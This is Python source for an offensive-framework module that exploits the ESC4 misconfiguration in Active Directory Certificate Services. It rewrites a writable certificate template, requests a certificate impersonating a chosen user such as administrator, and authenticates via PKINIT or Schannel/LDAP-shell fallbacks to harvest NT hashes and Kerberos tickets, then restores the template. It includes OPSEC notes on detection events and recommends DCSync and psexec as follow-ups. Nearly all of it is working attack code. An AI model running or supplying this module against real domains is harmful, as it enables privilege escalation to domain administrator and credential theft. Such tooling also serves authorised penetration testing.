"""
winxploit.modules.ad.adcs.esc4 - ESC4: Writable Certificate Template ACLs
===========================================================================

Exploits **ESC4** -- an Access Control List (ACL) misconfiguration on a
certificate template object that grants a low-privileged principal write
permissions.  The attacker modifies the template to become vulnerable to
ESC1, requests a certificate, then restores the original configuration.

**Vulnerability conditions**:

1. The attacker has one of the following DACL rights on the template:
   - ``WriteProperty`` / ``WriteDacl`` / ``WriteOwner``
   - ``GenericAll`` / ``GenericWrite``
   - ``FullControl``
2. The template is published to at least one CA.

**Attack flow**:

1. Save the current template configuration (for cleanup).
2. Modify the template to enable ``CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT``
   and add a client authentication EKU -- making it ESC1-vulnerable.
3. Request a certificate with the target user's UPN in the SAN.
4. Restore the original template configuration.
5. Authenticate with the certificate to obtain TGT/NT hash.

**OPSEC Considerations**:

- Template modification generates LDAP write events.
- Windows Security Event 4899 (Certificate template was updated) on DCs.
- The modification window should be kept as short as possible.
- The module automatically restores the template after exploitation.
- OPSEC rating: HIGH due to AD object modification.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg


class ESC4Module(BaseModule):
    """Exploit ESC4: modify a writable certificate template to enable ESC1,
    request a certificate for the target user, then restore the template.

    Typical usage::

        use ad/adcs/esc4
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set TEMPLATE_NAME WritableTemplate
        set TARGET_USER administrator@corp.local
        run
    """

    name = "ad/adcs/esc4"
    description = (
        "ESC4 -- modify writable certificate template ACLs to enable ESC1, "
        "request a privileged certificate, then restore the template"
    )
    authors = [
        "Will Schroeder (Certified Pre-Owned)",
        "Lee Christensen (Certified Pre-Owned)",
        "Oliver Lyak (Certipy)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "LDAP write to certificate template object",
        "Event ID 4899 (Certificate template updated) on Domain Controllers",
        "Certificate enrollment event (Event ID 4887) on the CA",
        "PKINIT Kerberos authentication events",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username with write access to template",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Template name with writable ACLs",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user UPN to impersonate",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="AUTO_RESTORE",
            description="Automatically restore the template after exploitation",
            option_type=OptionType.BOOLEAN,
            required=True,
            default=True,
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme for Certipy",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    async def check(self, session: Any) -> CheckResult:
        """Check if the template has writable ACLs (ESC4)."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            template_name = self.get_option("TEMPLATE_NAME")
            for tpl in find_result.vulnerable_templates:
                if tpl.template_name.lower() == template_name.lower():
                    is_esc4 = any("ESC4" in v.upper() for v in tpl.vulnerabilities)
                    if is_esc4:
                        return CheckResult.likely_vulnerable(
                            confidence=0.90,
                            details=(
                                f"Template '{template_name}' has writable ACLs (ESC4)"
                            ),
                        )

            return CheckResult.not_vulnerable(
                details=f"Template '{template_name}' does not appear writable",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute ESC4: modify template, request cert, restore template."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []
        template_restored = False

        ca_name = self.get_option("CA_NAME")
        template_name = self.get_option("TEMPLATE_NAME")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        auto_restore = self.get_option("AUTO_RESTORE")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append("  ESC4 -- Writable Template ACL Exploitation")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  CA:            {ca_name}")
        output_lines.append(f"  Template:      {template_name}")
        output_lines.append(f"  Target user:   {target_user}")
        output_lines.append(f"  Auto-restore:  {auto_restore}")
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # ------------------------------------------------------------------
            # Step 1: Modify template to be ESC1-vulnerable
            # ------------------------------------------------------------------
            output_lines.append(
                "[*] Step 1: Modifying template to enable enrollee-supplies-subject ..."
            )
            output_lines.append("[*]   Saving original configuration ...")

            modify_ok, modify_out = await wrapper.template_modify(
                session,
                template=template_name,
                save_old=True,
            )

            if not modify_ok:
                return ModuleResult.failure(
                    error=f"Failed to modify template '{template_name}': insufficient permissions",
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Template modified successfully!")
            output_lines.append("[+]   Original configuration saved for rollback")
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Request certificate with target UPN
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Requesting certificate with target UPN ...")

            req_result = await wrapper.req(
                session,
                ca=ca_name,
                template=template_name,
                upn=target_user,
                scheme=scheme,
            )

            if req_result.success and req_result.pfx_path:
                output_lines.append("[+] Certificate obtained!")
                output_lines.append(f"[+]   PFX: {req_result.pfx_path}")
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=req_result.pfx_path,
                    action=ArtifactAction.CREATED,
                    description=f"ESC4 certificate for {target_user}",
                ))
            else:
                output_lines.append("[-] Certificate request failed")

            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 3: Restore template
            # ------------------------------------------------------------------
            if auto_restore:
                output_lines.append("[*] Step 3: Restoring original template configuration ...")
                old_config = f"{template_name}.json"
                restore_ok, restore_out = await wrapper.template_restore(
                    session,
                    template=template_name,
                    configuration=old_config,
                )
                if restore_ok:
                    output_lines.append("[+] Template restored successfully!")
                    template_restored = True
                else:
                    output_lines.append(
                        "[!] WARNING: Template restoration failed! Manual cleanup required."
                    )
                output_lines.append("")

            # ------------------------------------------------------------------
            # Step 4: Validate and authenticate with certificate
            # ------------------------------------------------------------------
            if req_result.success and req_result.pfx_path:
                output_lines.append("[*] Step 4: Validating obtained certificate ...")
                pfx_check = CertipyWrapper.validate_pfx(req_result.pfx_path)
                if pfx_check.errors:
                    for err in pfx_check.errors:
                        output_lines.append(f"[!] PFX validation: {err}")
                if pfx_check.key_size:
                    output_lines.append(
                        f"[*]   Key: {pfx_check.key_type} {pfx_check.key_size} bits"
                    )
                if pfx_check.expired:
                    output_lines.append("[!] WARNING: Certificate is expired")
                if pfx_check.weak_key:
                    output_lines.append(
                        f"[!] WARNING: Key size {pfx_check.key_size} bits is below 2048"
                    )
                output_lines.append("")

                output_lines.append("[*] Step 5: Authenticating via PKINIT ...")
                auth_result = await wrapper.auth(
                    session,
                    pfx=req_result.pfx_path,
                    domain=domain,
                    dc_ip=self.get_option("RHOST"),
                )

                if auth_result.success and auth_result.nt_hash:
                    output_lines.append("[+] PKINIT authentication successful!")
                    output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or target_user,
                        value=auth_result.nt_hash,
                        source=f"ESC4 modified template '{template_name}'",
                    ))
                    if auth_result.ccache_path:
                        output_lines.append(f"[+]   ccache: {auth_result.ccache_path}")
                        artifacts.append(Artifact(
                            artifact_type=ArtifactType.FILE,
                            path=auth_result.ccache_path,
                            action=ArtifactAction.CREATED,
                            description=f"Kerberos TGT for {target_user}",
                        ))
                else:
                    output_lines.append(
                        "[-] PKINIT failed -- attempting fallback authentication ..."
                    )
                    # Try Schannel / LDAP shell fallback
                    fallback_result = await wrapper._try_schannel_auth(
                        session, req_result.pfx_path, auth_result
                    )
                    if not fallback_result.success:
                        fallback_result = await wrapper._try_ldap_shell_auth(
                            session, req_result.pfx_path, fallback_result
                        )
                    if fallback_result.success:
                        output_lines.append("[+] Fallback authentication succeeded!")
                        auth_result = fallback_result
                        if auth_result.nt_hash:
                            output_lines.append(
                                f"[+]   NT hash: {auth_result.nt_hash}"
                            )
                            credentials.append(CredentialInfo(
                                cred_type="ntlm_hash",
                                domain=domain,
                                username=auth_result.username or target_user,
                                value=auth_result.nt_hash,
                                source=f"ESC4 Schannel/LDAP fallback via '{template_name}'",
                            ))
                    else:
                        output_lines.append("[-] All authentication methods failed")

            # Summary
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC4 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append("  Template modified:  Yes")
            output_lines.append(
                f"  Template restored:  {'Yes' if template_restored else 'NO - MANUAL CLEANUP REQUIRED'}"
            )
            output_lines.append(f"  Certificate:        {'Obtained' if req_result.success else 'Failed'}")
            output_lines.append("=" * 72)

        except Exception as exc:
            # Best-effort restore on exception
            if auto_restore and not template_restored:
                try:
                    old_config = f"{template_name}.json"
                    await wrapper.template_restore(
                        session, template=template_name, configuration=old_config,
                    )
                    output_lines.append("[+] Template restored after error")
                except Exception:
                    output_lines.append("[!] Failed to restore template after error!")

            return ModuleResult.failure(
                error=f"ESC4 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC4",
                "ca_name": ca_name,
                "template_name": template_name,
                "target_user": target_user,
                "template_modified": True,
                "template_restored": template_restored,
                "certificate_obtained": req_result.success,
                "pfx_path": req_result.pfx_path,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=["credential/kerberos/dcsync", "lateral/psexec"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the modified template to its original configuration."""
        wrapper = self._build_wrapper()
        template_name = self.get_option("TEMPLATE_NAME")
        old_config = f"{template_name}.json"
        try:
            ok, _ = await wrapper.template_restore(
                session, template=template_name, configuration=old_config,
            )
            return ok
        except Exception:
            return False

    def _build_wrapper(self) -> CertipyWrapper:
        """Construct a CertipyWrapper with input validation."""
        target = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        sanitize_command_arg(target)
        sanitize_command_arg(domain)
        sanitize_command_arg(username)
        if password:
            sanitize_command_arg(password)
        if ntlm_hash:
            sanitize_command_arg(ntlm_hash)

        return CertipyWrapper(
            target=target,
            domain=domain,
            username=username,
            password=password,
            ntlm_hash=ntlm_hash,
        )
